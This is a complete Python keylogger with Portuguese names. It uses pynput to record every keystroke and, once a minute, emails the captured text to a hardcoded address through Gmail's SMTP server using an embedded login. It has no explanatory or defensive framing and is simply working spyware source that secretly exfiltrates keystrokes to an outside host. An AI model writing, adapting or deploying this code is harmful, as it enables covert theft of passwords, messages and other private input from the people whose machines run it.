from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

EMAIL_ORIGEM = "LGA1155@proton.me"
EMAIL_DESTINO = "LGA1155@proton.me"
SENHA_EMAIL = "bf728ecf"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print(f"Erro ao enviar: {e}")

        log = ""

    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError as e:
        match key:
            case keyboard.Key.space:
                log += " "
            case keyboard.Key.enter:
                log += "\n"
            case keyboard.Key.backspace:
                log += " [<] "
            case _:
                pass
        if key == keyboard.Key.space:   
            log += " "

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
    



